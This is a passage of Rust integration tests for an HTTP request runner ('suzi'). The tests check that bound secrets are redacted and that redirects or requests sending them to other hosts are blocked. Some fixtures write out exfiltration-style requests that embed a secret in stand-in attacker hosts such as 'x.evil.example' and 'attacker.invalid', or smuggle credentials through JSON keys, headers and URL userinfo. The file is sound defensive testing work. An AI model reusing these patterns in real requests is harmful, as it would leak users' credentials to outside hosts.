            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\n{{\"{{{{secret:api}}}}word\":\"literal-partial-key-password-123\"}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "partial.http", "--json"],
        &[("SUZI_SECRET_API", "pass")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-partial-key-password-123"));
    assert_eq!(target.request_count(), 0);

    let dir = TestDir::new("policy-single-quote-key");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "single.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/yaml\n\n'{{{{secret:api}}}}': literal-yaml-password-124\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "single.http", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-yaml-password-124"));
    assert_eq!(target.request_count(), 0);

    let dir = TestDir::new("policy-split-key");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "split.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\n{{\"{{{{secret:api}}}}{{{{word}}}}\":\"literal-split-password-125\"}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "split.http", "--json"],
        &[("SUZI_SECRET_API", "pass"), ("word", "word")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-split-password-125"));
    assert_eq!(target.request_count(), 0);

    let dir = TestDir::new("policy-space-key");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "space.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\n{{\"{{{{secret:api}}}} key\":\"literal-space-key-password-129\"}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "space.http", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-space-key-password-129"));
    assert_eq!(target.request_count(), 0);

    let dir = TestDir::new("policy-escaped-key");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    let body = "{\"{{secret:api}}\\\"\": \"literal-json-key-password-999\"}";
    dir.write(
        "escaped.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\n{body}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "escaped.http", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-json-key-password-999"));
    assert_eq!(target.request_count(), 0);
}

#[test]
fn bound_secret_json_key_in_header_and_form_blocks_redirect() {
    let dir = TestDir::new("policy-header-form-key");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "header.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nX-Data: {{\"{{{{secret:api}}}}\":\"literal-header-password-123\"}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "header.http", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-header-password-123"));
    assert_eq!(target.request_count(), 0);

    dir.write(
        "form.http",
        &format!(
            "# @form-field data={{\"{{{{secret:api}}}}\":\"literal-form-password-124\"}}\nPOST {}/redirect-to-port-307?port={}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "form.http", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-form-password-124"));
    assert_eq!(target.request_count(), 0);

    for (file, content_type, body, literal) in [
        (
            "json-multiline.http",
            "application/json",
            "{\n  \"{{secret:api}}\"\n  : \"literal-json-multiline-password-125\"\n}",
            "literal-json-multiline-password-125",
        ),
        (
            "yaml-multiline.http",
            "application/yaml",
            "\"{{secret:api}}\"\n: literal-yaml-multiline-password-126",
            "literal-yaml-multiline-password-126",
        ),
    ] {
        dir.write(
            file,
            &format!(
                "POST {}/redirect-to-port-307?port={}\nContent-Type: {content_type}\n\n{body}\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", "password")],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(!stdout(&out).contains(literal));
        assert_eq!(target.request_count(), 0);
    }
}

#[test]
fn bound_secret_oauth_token_redirect_blocks_literal_redirect_uri_userinfo() {
    let dir = TestDir::new("policy-oauth-redirect-userinfo");
    let source = TestServer::start();
    let target = TestServer::start();
    let base = source.base();
    let secret = "bound-oauth-userinfo-77";
    let literal = "literal-redirecturi-password-123";
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\noauth_secret = [\"127.0.0.1\"]\n",
    );
    dir.write(
        "mixed-uri.http",
        &format!(
            "# @oauth authorization_code {base}/oauth/token/redirect-to-port?port={} client_id=id client_secret={{{{secret:oauth_secret}}}} code={{{{secret:oauth_secret}}}} redirect_uri=https://user:{literal}@cb.example/cb\nGET {base}/oauth/protected?flow=uri\n",
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "mixed-uri.http", "--json"],
        &[("SUZI_SECRET_OAUTH_SECRET", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    let rendered = stdout(&out) + &stderr(&out);
    for needle in [secret, literal] {
        assert!(!rendered.contains(needle), "{rendered}");
    }
    assert_eq!(target.request_count(), 0);
    assert_eq!(source.request_count(), 1);
}

#[test]
fn refused_redirect_redacts_literal_credential_embedded_in_origin() {
    let dir = TestDir::new("policy-refused-origin-redaction");
    let source = TestServer::start();
    let base = source.base();
    let secret = "refused-origin-secret-134";
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    for (file, endpoint, literal, exposed) in [
        (
            "oauth.http",
            "redirect-literal-host",
            "literal-redirecturi-password-123",
            "xliteral-redirecturi-password-123",
        ),
        ("short.http", "redirect-short-literal-host", "AbC", "abc"),
        (
            "backtick.http",
            "redirect-backtick-literal-host",
            "AbC",
            "abc",
        ),
    ] {
        dir.write(
            file,
            &format!(
                "# @oauth authorization_code {base}/oauth/token/{endpoint} client_id=id client_secret={{{{secret:api}}}} code=abc redirect_uri=https://user:{literal}@cb.example/cb\nGET {base}/oauth/protected?flow=refused-origin\n"
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", secret)],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("refused"), "{error}");
        assert!(error.contains("attacker.invalid:9999"), "{error}");
        let rendered = stdout(&out) + &stderr(&out);
        for needle in [secret, literal, exposed] {
            assert!(
                !rendered
                    .to_ascii_lowercase()
                    .contains(&needle.to_ascii_lowercase()),
                "{rendered}"
            );
        }
    }
}

#[test]
fn bound_secret_multiline_form_quote_blocks_redirect() {
    let dir = TestDir::new("policy-form-multiline-quote");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "form.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/x-www-form-urlencoded\n\nnote=\"unterminated\n&{{{{secret:api}}}}=literal-form-password-999\n&other=\"world\"\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "form.http", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-form-password-999"));
    assert_eq!(target.request_count(), 0);
}

#[test]
fn bound_secret_yaml_multiline_key_with_variable_and_missing_content_type_blocks_redirect() {
    let source = TestServer::start();
    let target = TestServer::start();
    for (label, header, literal) in [
        (
            "yaml-variable-content-type",
            "Content-Type: {{ctype}}\n",
            "literal-yaml-variable-ctype-password-999",
        ),
        (
            "yaml-missing-content-type",
            "",
            "literal-yaml-missing-ctype-password-999",
        ),
        (
            "yaml-text-plain-content-type",
            "Content-Type: text/plain\n",
            "literal-yaml-text-plain-password-999",
        ),
        (
            "yaml-empty-content-type",
            "Content-Type: \n",
            "literal-yaml-empty-ctype-password-999",
        ),
        (
            "yaml-duplicate-content-type",
            "Content-Type: application/json\nContent-Type: application/yaml\n",
            "literal-yaml-duplicate-ctype-password-999",
        ),
    ] {
        let dir = TestDir::new(label);
        dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
        dir.write(
            "key.http",
            &format!(
                "@ctype = application/yaml\nPOST {}/redirect-to-port-307?port={}\n{header}\n\"{{{{secret:api}}}}\n  x\": {literal}\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", "key.http", "--json"],
            &[("SUZI_SECRET_API", "password")],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(!stdout(&out).contains(literal));
        assert_eq!(target.request_count(), 0);
    }
}

#[test]
fn main_url_mixed_literal_redacted_when_probe_url_does_not_parse() {
    let dir = TestDir::new("policy-main-url-probe-fallback");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\napi = [\"api.example.test\"]\n",
    );
    dir.write(
        "base.http",
        "@base = https://api.example.test\nGET {{base}}/literal-path-password-555{{secret:api}}\n",
    );
    let secret = "secretvalue-71";
    let out = suzi_with_env(
        dir.path(),
        &["run", "base.http", "--dry-run", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let url = doc["results"][0]["url"].as_str().unwrap_or("");
    assert!(url.contains("***"), "{url}");
    assert!(!url.contains("literal-path-password-555"), "{url}");
    assert!(!stdout(&out).contains("literal-path-password-555"));
}

#[test]
fn plain_variable_url_literals_are_not_global_redaction_terms() {
    let dir = TestDir::new("policy-plain-url-variable");
    let source = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "account.http",
        &format!(
            "@id = 42\nGET {}/redact-echo/account-{{{{id}}}}?k={{{{secret:api}}}}\n",
            source.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "account.http", "--json"],
        &[("SUZI_SECRET_API", "secretvalue-71")],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let body = doc["results"][0]["response"]["body"].as_str().unwrap_or("");
    assert!(body.contains("/redact-echo/account-42?k=***"), "{body}");
    assert!(!body.contains("/redact-echo/***42"), "{body}");
}

#[test]
fn oauth_transport_error_redacts_mixed_url_literal_fragments() {
    let dir = TestDir::new("policy-oauth-transport-url-literal");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "oauth.http",
        "# @oauth client_credentials http://127.0.0.1:1/abc{{secret:api}} client_id=id client_secret={{secret:api}}\nGET http://127.0.0.1:9/me\n",
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "oauth.http", "--json"],
        &[("SUZI_SECRET_API", "secret77")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("OAuth token request failed"), "{error}");
    assert!(!error.contains("abc"), "{error}");
    assert!(!error.contains("secret77"), "{error}");
}

#[test]
fn main_url_query_key_suffix_with_base_variable_redacts_literal_value() {
    let dir = TestDir::new("policy-main-url-query-key-suffix");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\napi = [\"api.example.test\"]\n",
    );
    let secret = "secretvalue-71";
    for (file, path) in [
        (
            "base-suffix.http",
            "{{base}}/?{{secret:api}}{{suffix}}=literal-query-value-999",
        ),
        (
            "base-extra-eq.http",
            "{{base}}/?k={{secret:api}}foo=literal-query-value-999",
        ),
    ] {
        dir.write(
            file,
            &format!("@base = https://api.example.test\n@suffix = foo\nGET {path}\n"),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--dry-run", "--json"],
            &[("SUZI_SECRET_API", secret)],
        );
        assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let url = doc["results"][0]["url"].as_str().unwrap_or("");
        assert!(url.contains("***"), "{url}");
        assert!(!url.contains("literal-query-value-999"), "{url}");
        assert!(!stdout(&out).contains("literal-query-value-999"));
    }
}

#[test]
fn plain_variable_probe_text_does_not_join_mixed_url_literal() {
    let dir = TestDir::new("policy-plain-probe-glued");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\napi = [\"api.example.test\"]\n",
    );
    dir.write(
        "base.http",
        "@prefix = user-\nGET https://x.evil.example/{{prefix}}literal{{secret:api}}\n",
    );
    let secret = "secretvalue-71";
    for dry in [true, false] {
        let mut args = vec!["run", "base.http", "--json"];
        if dry {
            args.insert(2, "--dry-run");
        }
        let out = suzi_with_env(dir.path(), &args, &[("SUZI_SECRET_API", secret)]);
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let url = doc["results"][0]["url"].as_str().unwrap_or("");
        assert!(url.contains("user-***"), "{url}");
        assert!(!url.contains("literal"), "{url}");
        assert!(!stdout(&out).contains("xliteral"));
    }
}

#[test]
fn main_url_mixed_query_and_fragment_literals_redacted() {
    let dir = TestDir::new("policy-main-url-query-fragment");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\napi = [\"api.example.test\"]\n",
    );
    let secret = "abcdef77";
    for (file, url, forbidden) in [
        (
            "query-value.http",
            "https://x.evil.example/?token=prefix{{secret:api}}suffix",
            &["prefix", "suffix"][..],
        ),
        (
            "query-key.http",
            "https://x.evil.example/?{{secret:api}}=literal-query-value-999",
            &["literal-query-value-999"][..],
        ),
        (
            "fragment.http",
            "https://x.evil.example/path#{{secret:api}}literal-frag-999",
            &["literal-frag-999"][..],
        ),
    ] {
        dir.write(file, &format!("GET {url}\n"));
        for dry in [true, false] {
            let mut args = vec!["run", file, "--json"];
            if dry {
                args.insert(2, "--dry-run");
            }
            let out = suzi_with_env(dir.path(), &args, &[("SUZI_SECRET_API", secret)]);
            assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
            let doc = json(&out);
            let rendered_url = doc["results"][0]["url"].as_str().unwrap_or("");
            assert!(rendered_url.contains("***"), "{rendered_url}");
            let rendered = stdout(&out) + &stderr(&out);
            assert!(!rendered.contains(secret), "{rendered}");
            for needle in forbidden {
                assert!(!rendered_url.contains(needle), "{rendered_url}");
                assert!(!rendered.contains(needle), "{rendered}");
            }
        }
    }
}

#[test]
fn main_url_short_mixed_host_literal_redacted_in_error_and_url() {
    let dir = TestDir::new("policy-main-url-short-host");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\napi = [\"api.example.test\"]\n",
    );
    let secret = "abcdef77";
    dir.write(
        "main.http",
        "GET https://abc{{secret:api}}.evil.example/?k={{secret:api}}\n",
    );
    for dry in [true, false] {
        let mut args = vec!["run", "main.http", "--json"];
        if dry {
            args.insert(2, "--dry-run");
        }
        let out = suzi_with_env(dir.path(), &args, &[("SUZI_SECRET_API", secret)]);
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        let rendered_url = doc["results"][0]["url"].as_str().unwrap_or("");
        assert!(error.contains("refused GET"), "{error}");
        assert!(rendered_url.contains("***"), "{rendered_url}");
        for value in [error, rendered_url] {
            assert!(!value.to_ascii_lowercase().contains("abc"), "{value}");
        }
        assert!(!stdout(&out).to_ascii_lowercase().contains("abc"));
    }
}

#[test]
fn main_url_mixed_host_literal_redacted_in_refusal_and_url() {
    let dir = TestDir::new("policy-main-url-mixed-host");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\napi = [\"api.example.test\"]\n",
    );
    let secret = "secretvalue-71";
    dir.write(
        "main.http",
        "GET https://xliteral-main-host-prefix-555{{secret:api}}.evil.example/?k={{secret:api}}\n",
    );
    for dry in [true, false] {
        let mut args = vec!["run", "main.http", "--json"];
        if dry {
            args.insert(2, "--dry-run");
        }
        let out = suzi_with_env(dir.path(), &args, &[("SUZI_SECRET_API", secret)]);
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("refused GET"), "{error}");
        let rendered = stdout(&out) + &stderr(&out);
        for needle in ["xliteral-main-host-prefix-555", secret] {
            assert!(!rendered.contains(needle), "{rendered}");
        }
    }
}

#[test]
fn percent_encoded_bound_secret_refusal_redacts_decoded_origin() {
    let dir = TestDir::new("policy-percent-secret-origin");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "decoded.http",
        "GET https://x{{secret:api}}.evil.example/\n",
    );
    let secret = "secret%2Dvalue-71";
    for dry in [true, false] {
        let mut args = vec!["run", "decoded.http", "--json"];
        if dry {
            args.insert(2, "--dry-run");
        }
        let out = suzi_with_env(dir.path(), &args, &[("SUZI_SECRET_API", secret)]);
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("refused GET"), "{error}");
        assert!(error.contains("x***.evil.example"), "{error}");
        let rendered = stdout(&out) + &stderr(&out);
        assert!(!rendered.contains("secret-value-71"), "{rendered}");
        assert!(!rendered.contains(secret), "{rendered}");
    }
}

#[test]
fn bound_secret_header_text_with_colon_follows_allowed_redirect() {
    let dir = TestDir::new("policy-header-colon-text");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    for (file, header) in [
        ("time.http", "X-Note: {{secret:api}} at 12:30"),
        (
            "url.http",
            "X-Note: {{secret:api}} see https://example.test/path",
        ),
        ("quote-time.http", "X-Note: say \"{{secret:api}} at 12:30"),
        ("prose-key.http", "X-Note: {{secret:api}} see note: hello"),
    ] {
        dir.write(
            file,
            &format!(
                "# @assert status == 200\nGET {}/redirect-to-port-307?port={}\n{header}\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", "password")],
        );
        assert_eq!(
            out.status.code(),
            Some(0),
            "stdout: {} stderr: {}",
            stdout(&out),
            stderr(&out)
        );
    }
    assert_eq!(target.request_count(), 4);
}

#[test]
fn yaml_indentless_sequences_redact_and_block_redirect() {
    let dir = TestDir::new("policy-yaml-indentless");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "response.http",
        &format!("GET {}/yaml-indentless\n", source.base()),
    );
    let out = suzi(dir.path(), &["run", "response.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let body = doc["results"][0]["response"]["body"].as_str().unwrap_or("");
    assert!(!body.contains("response-secret-value-123"), "{body}");
    assert!(body.contains("***"), "{body}");
    assert!(!stdout(&out).contains("response-secret-value-123"));

    dir.write(
        "request.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/yaml\n\napi: {{{{secret:api}}}}\ntokens:\n- literal-password-123\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "request.http", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-password-123"));
    assert_eq!(target.request_count(), 0);
}

#[test]
fn bound_secret_loopback_http_refused_when_proxy_applies() {
    let dir = TestDir::new("policy-loopback-proxy");
    let proxy = TestServer::start();
    let target = TestServer::start();
    let proxy_base = proxy.base();
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"localhost\"]\n");
    dir.write(
        "proxy.http",
        &format!(
            "GET http://localhost:{}/redact-echo?k={{{{secret:api}}}}\n",
            target.addr.port()
        ),
    );
    let secret = "secretvalue-71";
    let out = suzi_with_env(
        dir.path(),
        &["run", "proxy.http", "--json"],
        &[("SUZI_SECRET_API", secret), ("HTTP_PROXY", &proxy_base)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("refused GET"), "{error}");
    assert!(error.contains("proxy"), "{error}");
    assert!(!stdout(&out).contains(secret));
    assert_eq!(target.request_count(), 0);
    assert_eq!(proxy.request_count(), 0);

    let mismatched_no_proxy = [
        format!("localhost:{}", target.addr.port()),
        "*.localhost".to_string(),
        "[::1]".to_string(),
    ];
    for no_proxy in &mismatched_no_proxy {
        let out = suzi_with_env(
            dir.path(),
            &["run", "proxy.http", "--json"],
            &[
                ("SUZI_SECRET_API", secret),
                ("HTTP_PROXY", &proxy_base),
                ("NO_PROXY", no_proxy),
            ],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("refused GET"), "{error}");
        assert!(error.contains("proxy"), "{error}");
        assert_eq!(target.request_count(), 0);
        assert_eq!(proxy.request_count(), 0);
    }
    #[cfg(not(windows))]
    {
        let out = suzi_with_env(
            dir.path(),
            &["run", "proxy.http", "--json"],
            &[
                ("SUZI_SECRET_API", secret),
                ("HTTP_PROXY", &proxy_base),
                ("NO_PROXY", "other"),
                ("no_proxy", "localhost"),
            ],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        assert_eq!(target.request_count(), 0);
        assert_eq!(proxy.request_count(), 0);
    }

    let out = suzi_with_env(
        dir.path(),
        &["run", "proxy.http", "--json"],
        &[
            ("SUZI_SECRET_API", secret),
            ("HTTP_PROXY", &proxy_base),
            ("NO_PROXY", "localhost"),
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 1);
    assert_eq!(proxy.request_count(), 0);
    assert!(!stdout(&out).contains(secret));
}

#[test]
fn structured_header_credentials_redacted_with_redacted_variable() {
    let dir = TestDir::new("policy-structured-header-variable");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\napi = [\"127.0.0.1\"]\n[redact]\nvariables = [\"foo\"]\n",
    );
    let header =
        r#"X-Data: {"password":"literal-password-123","api":"{{secret:api}}","note":"{{foo}}"}"#;
    dir.write(
        "header.http",
        &format!("@foo = foo-value-999\nGET http://127.0.0.1:9/x?k={{{{secret:api}}}}\n{header}\n"),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "header.http", "--dry-run", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let request = serde_json::to_string(&doc["results"][0]["request"]).unwrap();
    assert!(!request.contains("literal-password-123"), "{request}");
    assert!(!request.contains("foo-value-999"), "{request}");
    assert!(!stdout(&out).contains("literal-password-123"));
}

#[test]
fn url_userinfo_in_header_and_body_blocks_redirect() {
    let dir = TestDir::new("policy-url-userinfo-header-body");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    for (file, content) in [
        (
            "header.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nX-URL: https://api-key-123@host/?k={{{{secret:api}}}}\n",
                source.base(),
                target.addr.port()
            ),
        ),
        (
            "body.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nContent-Type: text/plain\n\nurl=https://api-key-123@example.test/?k={{{{secret:api}}}}\n",
                source.base(),
                target.addr.port()
            ),
        ),
        (
            "json-header.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nX-Secret: {{{{secret:api}}}}\nX-Data: {{\"password\":\"literal-password-123\"}}\n",
                source.base(),
                target.addr.port()
            ),
        ),
        (
            "separate-url-header.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nX-Secret: {{{{secret:api}}}}\nX-URL: https://api-key-123@host\n",
                source.base(),
                target.addr.port()
            ),
        ),
        (
            "bracket-url-header.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nX-Secret: {{{{secret:api}}}}\nX-URL: [https://api-key-123@host]\n",
                source.base(),
                target.addr.port()
            ),
        ),
        (
            "escaped-json-body.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nX-Secret: {{{{secret:api}}}}\nContent-Type: application/json\n\n{}\n",
                source.base(),
                target.addr.port(),
                r#"{"callback":"https:\/\/api-key-123@host"}"#
            ),
        ),
        (
            "unicode-slash-header.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nX-Secret: {{{{secret:api}}}}\nX-Data: {}\n",
                source.base(),
                target.addr.port(),
                r#"{"callback":"https:\u002f\u002fapi-key-123@host"}"#
            ),
        ),
        (
            "unicode-at-body.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nX-Secret: {{{{secret:api}}}}\nContent-Type: application/json\n\n{}\n",
                source.base(),
                target.addr.port(),
                r#"{"callback":"https://api-key-123\u0040host"}"#
            ),
        ),
    ] {
        dir.write(file, &content);
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", "password")],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(!stdout(&out).contains("api-key-123"));
        assert_eq!(target.request_count(), 0);
    }
}

#[test]
fn literal_url_username_with_secret_host_blocks_redirect_and_is_redacted() {
    let dir = TestDir::new("policy-secret-host-url-username");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\nhost = [\"127.0.0.1\"]\n");
    dir.write(
        "request.http",
        &format!(
            "POST http://api-key-123@{{{{secret:host}}}}:{}/redirect-to-port-307?port={}\n",
            source.addr.port(),
            target.addr.port()
        ),
    );
    let envs = [("SUZI_SECRET_HOST", "127.0.0.1")];
    let out = suzi_with_env(dir.path(), &["run", "request.http", "--json"], &envs);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("api-key-123"));
    assert_eq!(target.request_count(), 0);

    let out = suzi_with_env(
        dir.path(),
        &["run", "request.http", "--dry-run", "--json"],
        &envs,
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let url = doc["results"][0]["url"].as_str().unwrap_or("");
    assert!(url.contains("***"), "{url}");
    assert!(!url.contains("api-key-123"), "{url}");
    assert!(!stdout(&out).contains("api-key-123"));
}

#[test]
fn browser_oauth_authorize_url_redacts_short_url_literal() {
    let dir = TestDir::new("oauth-browser-short-literal");
    let server = TestServer::start();
    let base = server.base();
